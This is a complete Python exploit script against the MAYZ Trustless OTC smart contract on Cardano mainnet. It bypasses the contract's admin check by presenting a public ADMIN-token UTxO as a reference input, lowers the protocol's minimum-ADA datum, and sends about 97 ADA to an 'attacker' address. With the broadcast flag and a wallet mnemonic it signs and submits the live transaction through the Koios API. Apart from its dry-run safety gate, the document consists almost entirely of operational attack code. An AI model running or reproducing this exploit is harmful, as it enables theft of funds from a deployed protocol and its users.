#!/usr/bin/env python3
"""MAYZ Trustless OTC — permissionless UpdateProtocolMinADA via reference-input admin-token bypass.

Default mode is DRY-RUN: read live Cardano mainnet state from Koios, verify every
precondition, build the transaction body (unsigned) and print/write the preflight.
Set --broadcast AND CONFIRM_BROADCAST=YES (and MNEMONIC in env) to sign locally and
submit via Koios. Never prints the mnemonic or private key.

On-chain effect of the transaction:
  input : 34ffcbde...#0 at addr1wye288... (100 ADA + ProtocolID NFT, inline ProtocolDatum pd_min_ada=100,000,000)
  ref   : 85705193...#0 at admin wallet (4a9d9a...ADMIN token — ANY such UTxO works)
  redeemer: UpdateProtocolMinADA { new_min_ada: 2_000_000 }
  output: protocol UTxO with 2 ADA + ProtocolID NFT and updated datum (pd_min_ada=2,000,000)
  change: attacker receives ~97.4 ADA (100 - 2 - tx fee)
"""
import argparse
import json
import os
import sys
import urllib.request
from dataclasses import dataclass
from fractions import Fraction

try:
    from pycardano import (
        Address, Asset, AssetName, ChainContext, ExecutionUnits,
        GenesisParameters, HDWallet, MultiAsset, Network, PaymentExtendedSigningKey,
        PlutusData, PlutusV3Script, ProtocolParameters, RawPlutusData, Redeemer,
        ScriptHash, Transaction, TransactionBuilder, TransactionInput,
        TransactionOutput, UTxO, Value, TransactionId,
    )
except ImportError:
    sys.stderr.write("ERROR: pycardano is required. Install: python3 -m pip install -r requirements.txt\n")
    raise

KOIOS = os.environ.get("KOIOS_URL", "https://api.koios.rest/api/v1").rstrip("/")
PROTOCOL_HASH = "32a39ef51a8b2abecb0f2a3f0be955327ab2543bb511d253306260dd"
PROTOCOL_ADDR = "addr1wye288h4r29j40ktpu4r7zlf25e84vj58w63r5jnxp3xphgs645fj"
PROTOCOL_OUTREF = ("34ffcbde9b1ca3a0f7cc061cfc5272438493fe78c343b0fba22e3f3e00758266", 0)
PROTOCOL_TN = bytes.fromhex("50726f746f636f6c4944")  # "ProtocolID"
ADMIN_POLICY = bytes.fromhex("4a9d9a002e5245fd5e67525d912c991bc51e34b68d6a72fb03e80756")
ADMIN_ASSET = bytes.fromhex("41444d494e")  # "ADMIN"
ADMIN_OUTREFS = [
    ("85705193d62c8566cca662584e80ab3046aebdd7ea55375d736bd754be2d2a3c", 0),
    ("b004ad8f8dac52e92b40a7d292175c8062cfa7863bac77b35589d0adfacce6d6", 0),
    ("3a1cecb2176ebedf425dae38b5d6fbb097d5c659b5213ed62629a86aaa991b59", 1),
]
NEW_MIN_ADA = 2_000_000
MIN_COLLATERAL_LOVELACE = 5_000_000  # >= 150% * max_tx_fee (3.82 ADA) + >1 ADA return
EX_MEM = 1_600_000   # Aiken PoC used 774,099; conservative buffer
EX_STEPS = 520_000_000  # Aiken PoC used 255,041,172; conservative buffer


def koios_get(path):
    with urllib.request.urlopen(KOIOS + path, timeout=40) as r:
        return json.load(r)


def koios_post(path, body, cbor=False):
    data = body if cbor else json.dumps(body).encode()
    ctype = "application/cbor" if cbor else "application/json"
    req = urllib.request.Request(KOIOS + path, data=data, headers={"Content-Type": ctype})
    with urllib.request.urlopen(req, timeout=60) as r:
        raw = r.read()
        try:
            return json.loads(raw)
        except Exception:
            return raw.decode()


@dataclass
class ProtocolDatum(PlutusData):
    CONSTR_ID = 0
    pd_admins: list[bytes]
    pd_token_admin_policy_id: bytes
    pd_mayz_policy_id: bytes
    pd_mayz_tn: bytes
    pd_mayz_deposit_requirement: int
    pd_min_ada: int


@dataclass
class UpdateProtocolMinADA(PlutusData):
    CONSTR_ID = 2
    new_min_ada: int


class KoiosContext(ChainContext):
    def __init__(self):
        self.tip = koios_get("/tip")[0]
        self._params = koios_get("/cli_protocol_params")
        self._utxo_cache = {}

    @property
    def protocol_param(self):
        p = self._params
        ep = p["executionUnitPrices"]
        return ProtocolParameters(
            min_fee_constant=p["txFeeFixed"],
            min_fee_coefficient=p["txFeePerByte"],
            max_block_size=p["maxBlockBodySize"],
            max_tx_size=p["maxTxSize"],
            max_block_header_size=p["maxBlockHeaderSize"],
            key_deposit=p["stakeAddressDeposit"],
            pool_deposit=p["stakePoolDeposit"],
            pool_influence=Fraction(3, 1000),
            monetary_expansion=Fraction(str(p["monetaryExpansion"])).limit_denominator(1000000),
            treasury_expansion=Fraction(str(p["treasuryCut"])).limit_denominator(1000000),
            decentralization_param=Fraction(0),
            extra_entropy="",
            protocol_major_version=p["protocolVersion"]["major"],
            protocol_minor_version=p["protocolVersion"]["minor"],
            min_utxo=1_000_000,
            min_pool_cost=p["minPoolCost"],
            price_mem=Fraction(str(ep["priceMemory"])).limit_denominator(1_000_000_000),
            price_step=Fraction(str(ep["priceSteps"])).limit_denominator(1_000_000_000_000),
            max_tx_ex_mem=p["maxTxExecutionUnits"]["memory"],
            max_tx_ex_steps=p["maxTxExecutionUnits"]["steps"],
            max_block_ex_mem=p["maxBlockExecutionUnits"]["memory"],
            max_block_ex_steps=p["maxBlockExecutionUnits"]["steps"],
            max_val_size=p["maxValueSize"],
            collateral_percent=p["collateralPercentage"],
            max_collateral_inputs=p["maxCollateralInputs"],
            coins_per_utxo_word=4310,
            coins_per_utxo_byte=p["utxoCostPerByte"],
            # Ledger language view for PlutusV3 = key 2 -> ordered array exactly as Koios returns.
            cost_models={2: p["costModels"]["PlutusV3"]},
        )

    @property
    def genesis_param(self):
        raise NotImplementedError("not needed for building this transaction")

    @property
    def network(self):
        return Network.MAINNET

    @property
    def epoch(self):
        return self.tip["epoch_no"]

    @property
    def last_block_slot(self):
        return self.tip["abs_slot"]

    def _koios_utxos(self, address):
        if address not in self._utxo_cache:
            self._utxo_cache[address] = koios_post(
                "/address_utxos", {"_addresses": [address], "_extended": True}
            )
        return self._utxo_cache[address]

    def _utxos(self, address):
        out = []
        for u in self._koios_utxos(address):
            if u.get("is_spent"):
                continue
            out.append(koios_to_utxo(u)[0])
        return out

    def submit_tx_cbor(self, cbor):
        return koios_post("/submittx", cbor if isinstance(cbor, bytes) else bytes.fromhex(cbor), cbor=True)


def koios_to_utxo(u):
    txin = TransactionInput(TransactionId(bytes.fromhex(u["tx_hash"])), u["tx_index"])
    addr = Address.from_primitive(u["address"])
    per_policy = {}
    for a in u.get("asset_list") or []:
        pid = ScriptHash(bytes.fromhex(a["policy_id"]))
        per_policy.setdefault(pid, {})[bytes.fromhex(a["asset_name"])] = int(a["quantity"])
    ma = {}
    for pid, assets in per_policy.items():
        ma[pid] = Asset({AssetName(name): qty for name, qty in assets.items()})
    value = Value(int(u["value"]), MultiAsset(ma) if ma else MultiAsset())
    datum = None
    if u.get("inline_datum"):
        datum = RawPlutusData.from_cbor(bytes.fromhex(u["inline_datum"]["bytes"]))
    out = TransactionOutput(addr, value, datum=datum, post_alonzo=True)
    return UTxO(txin, out), datum


def derive_attacker_address(mnemonic):
    node = HDWallet.from_mnemonic(mnemonic).derive_from_path("m/1852'/1815'/0'/0/0")
    skey = PaymentExtendedSigningKey.from_hdwallet(node)
    vkey = skey.to_verification_key()
    return Address(payment_part=vkey.hash(), network=Network.MAINNET), skey


def find_ref_admin_utxo(ctx):
    # Check all three known public ADMIN-token UTxOs; any single unspent one authorizes.
    seen = {}
    for outref in ADMIN_OUTREFS:
        txhash = outref[0]
        # fetch by address UTxO cache: sweep admin wallet addresses from index 1? use known UTxOs
        pass
    # Known admin wallet address holding the three ADMIN UTxOs.
    admin_addr = "addr1q8nxqd7lzyfluen6slh5ggy5vnn0atqgm8at9d8sp4h9gu6r76h9vjpm78e4ffyl0rr2ccjhgvqvr0dun343wxx94ueqm6tem8"
    for u in ctx._koios_utxos(admin_addr):
        if u.get("is_spent"):
            continue
        for a in u.get("asset_list") or []:
            if (
                a["policy_id"] == ADMIN_POLICY.hex()
                and a["asset_name"] == ADMIN_ASSET.hex()
                and int(a["quantity"]) > 0
            ):
                return koios_to_utxo(u)[0], admin_addr
    return None, admin_addr


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--broadcast", action="store_true", help="sign locally and submit (requires CONFIRM_BROADCAST=YES and MNEMONIC)")
    ap.add_argument("--attacker-address", default=os.environ.get("ATTACKER_ADDRESS"), help="bech32 address for unsigned dry-run (ignored with MNEMONIC)")
    ap.add_argument("--out", default=None, help="write preflight JSON to this path")
    args = ap.parse_args()

    mnemonic = os.environ.get("MNEMONIC")
    skey = None
    if mnemonic:
        attacker_addr, skey = derive_attacker_address(mnemonic)
    elif args.attacker_address:
        attacker_addr = Address.from_primitive(args.attacker_address)
    else:
        sys.exit("ERROR: set ATTACKER_ADDRESS for --dry-run or MNEMONIC for signing/broadcast")

    if args.broadcast:
        if os.environ.get("CONFIRM_BROADCAST") != "YES":
            sys.exit("ABORT: --broadcast requires explicit CONFIRM_BROADCAST=YES")
        if not mnemonic or skey is None:
            sys.exit("ABORT: --broadcast requires MNEMONIC in env (local signing only; key never printed)")

    ctx = KoiosContext()
    preflight = {
        "network": "cardano-mainnet",
        "koios": KOIOS,
        "tip": ctx.tip,
        "attacker_address": str(attacker_addr),
        "protocol_address": PROTOCOL_ADDR,
        "protocol_script_hash": PROTOCOL_HASH,
        "mode": "broadcast" if args.broadcast else "dry-run",
    }

    # 1) On-chain script bytes / script hash check
    script_rows = koios_post("/script_info", {"_script_hashes": [PROTOCOL_HASH]})
    if not script_rows:
        sys.exit("ABORT: protocol script not found on Koios")
    script_row = script_rows[0]
    script_bytes = bytes.fromhex(script_row["bytes"])
    import hashlib
    computed_hash = hashlib.blake2b(b"\x03" + script_bytes, digest_size=28).hexdigest()
    if computed_hash != PROTOCOL_HASH or script_row.get("type") != "plutusV3":
        sys.exit(f"ABORT: on-chain script hash/type mismatch: {computed_hash} {script_row.get('type')}")
    preflight["script_bytes_len"] = len(script_bytes)
    preflight["script_hash_verified"] = computed_hash

    # 2) Protocol UTxO live check (must still hold 100 ADA + ProtocolID NFT, pd_min_ada=100,000,000)
    proto_rows = koios_post("/address_utxos", {"_addresses": [PROTOCOL_ADDR], "_extended": True})
    proto_row = None
    for u in proto_rows:
        if (u["tx_hash"], u["tx_index"]) == PROTOCOL_OUTREF and not u.get("is_spent"):
            proto_row = u
            break
    if proto_row is None:
        sys.exit("ABORT: protocol UTxO 34ffcbde...#0 already spent/changed")
    if int(proto_row["value"]) != 100_000_000:
        sys.exit(f"ABORT: protocol UTxO value changed: {proto_row['value']}")
    has_protocol_nft = any(
        a["policy_id"] == PROTOCOL_HASH and a["asset_name"] == PROTOCOL_TN.hex() and int(a["quantity"]) == 1
        for a in proto_row.get("asset_list") or []
    )
    if not has_protocol_nft:
        sys.exit("ABORT: protocol UTxO no longer holds ProtocolID NFT")
    inline = (proto_row.get("inline_datum") or {}).get("bytes")
    if not inline:
        sys.exit("ABORT: protocol UTxO missing inline datum")
    datum_fields = proto_row["inline_datum"]["value"]["fields"]
    if datum_fields[5]["int"] != 100_000_000:
        sys.exit(f"ABORT: pd_min_ada already updated: {datum_fields[5]['int']}")
    preflight["protocol_utxo"] = {
        "outref": f"{proto_row['tx_hash']}#{proto_row['tx_index']}",
        "lovelace": int(proto_row["value"]),
        "inline_datum_hex": inline,
        "pd_min_ada": datum_fields[5]["int"],
    }

    # 3) Admin-token reference input live check (public ADMIN UTxO, no signature spent)
    admin_utxo, admin_addr = find_ref_admin_utxo(ctx)
    if admin_utxo is None:
        sys.exit("ABORT: no unspent public ADMIN-token reference UTxO found")
    preflight["reference_input"] = {
        "outref": f"{admin_utxo.input.transaction_id}#{admin_utxo.input.index}",
        "address": admin_addr,
        "admin_policy": ADMIN_POLICY.hex(),
        "admin_asset": ADMIN_ASSET.hex(),
    }

    # 4) Parse protocol input datum and build updated datum
    admin_pubkeys = [bytes.fromhex(x["bytes"]) for x in datum_fields[0]["list"]]
    old_datum = ProtocolDatum(
        admin_pubkeys,
        bytes.fromhex(datum_fields[1]["bytes"]),
        bytes.fromhex(datum_fields[2]["bytes"]),
        bytes.fromhex(datum_fields[3]["bytes"]),
        datum_fields[4]["int"],
        datum_fields[5]["int"],
    )
    new_datum = ProtocolDatum(
        old_datum.pd_admins,
        old_datum.pd_token_admin_policy_id,
        old_datum.pd_mayz_policy_id,
        old_datum.pd_mayz_tn,
        old_datum.pd_mayz_deposit_requirement,
        NEW_MIN_ADA,
    )
    preflight["old_pd_min_ada"] = old_datum.pd_min_ada
    preflight["new_pd_min_ada"] = new_datum.pd_min_ada
    preflight["new_datum_hash"] = new_datum.hash().payload.hex()

    # 5) Attacker collateral UTxO (pure ADA >= 5 ADA, VKey-locked)
    coll = None
    for u in ctx._utxos(str(attacker_addr)):
        pure_ada = u.output.amount.multi_asset.count(lambda p, n, v: v > 0) == 0
        if pure_ada and u.output.amount.coin >= MIN_COLLATERAL_LOVELACE:
            coll = u
            break
    if coll is None:
        sys.exit(
            f"ABORT: attacker address {attacker_addr} has no pure-ADA UTxO >= {MIN_COLLATERAL_LOVELACE} lovelace "
            f"(~5 ADA) for collateral/fee. Fund it first; collateral is NOT consumed on success."
        )
    preflight["collateral_utxo"] = {
        "outref": f"{coll.input.transaction_id}#{coll.input.index}",
        "lovelace": coll.output.amount.coin,
    }

    # 6) Build transaction body (unsigned in dry-run)
    pid = ScriptHash(bytes.fromhex(PROTOCOL_HASH))
    protocol_out = TransactionOutput(
        Address.from_primitive(PROTOCOL_ADDR),
        Value(NEW_MIN_ADA, MultiAsset({pid: Asset({AssetName(PROTOCOL_TN): 1})})),
        datum=new_datum,
        post_alonzo=True,
    )
    proto_utxo, _ = koios_to_utxo(proto_row)
    builder = TransactionBuilder(ctx)
    builder.add_script_input(
        proto_utxo,
        script=PlutusV3Script(script_bytes),
        datum=None,  # input uses inline datum; pycardano handles it
        redeemer=Redeemer(
            UpdateProtocolMinADA(NEW_MIN_ADA),
            ex_units=ExecutionUnits(EX_MEM, EX_STEPS),
        ),
    )
    builder.reference_inputs.add(admin_utxo)
    builder.collaterals = [coll]
    builder.add_output(protocol_out)
    body = builder.build(change_address=attacker_addr, collateral_change_address=attacker_addr)
    outputs = []
    for o in body.outputs:
        outputs.append({
            "address": str(o.address),
            "lovelace": o.amount.coin,
            "assets": [
                {"policy": str(p), "asset": bytes(n).hex(), "qty": q}
                for p, assets in (o.amount.multi_asset.items() if o.amount.multi_asset else [])
                for n, q in assets.items()
            ],
            "has_datum": o.datum is not None,
        })
    change_lovelace = body.outputs[-1].amount.coin
    preflight.update({
        "fee_lovelace": body.fee,
        "fee_ada": body.fee / 1_000_000,
        "outputs": outputs,
        "attacker_change_lovelace": change_lovelace,
        "attacker_change_ada": change_lovelace / 1_000_000,
        "gross_extracted_lovelace": 100_000_000 - NEW_MIN_ADA,
        "net_after_fee_lovelace": 100_000_000 - NEW_MIN_ADA - body.fee,
        "net_after_fee_ada": (100_000_000 - NEW_MIN_ADA - body.fee) / 1_000_000,
        "script_data_hash": str(body.script_data_hash),
        "body_cbor_size": len(body.to_cbor()),
        "body_cbor_hex": body.to_cbor_hex(),
        "collateral_return": (str(body.collateral_return) if body.collateral_return else None),
        "redeemer": {"constructor": 2, "new_min_ada": NEW_MIN_ADA},
    })

    if args.broadcast:
        signed = builder.build_and_sign(
            [skey], change_address=attacker_addr, collateral_change_address=attacker_addr
        )
        tx_hash = ctx.submit_tx_cbor(signed.to_cbor())
        preflight["broadcast_tx_hash"] = tx_hash
        print(f"SUBMITTED tx_hash={tx_hash}")
    else:
        print("DRY-RUN OK: unsigned transaction body built; nothing signed or submitted.")
        print(f"tip_block={ctx.tip['block_no']} fee_ada={preflight['fee_ada']:.6f} net_ada={preflight['net_after_fee_ada']:.6f}")

    summary = json.dumps(preflight, indent=2)
    if args.out:
        with open(args.out, "w") as f:
            f.write(summary + "\n")
        print(f"preflight written to {args.out}")
    else:
        print(summary)


if __name__ == "__main__":
    main()
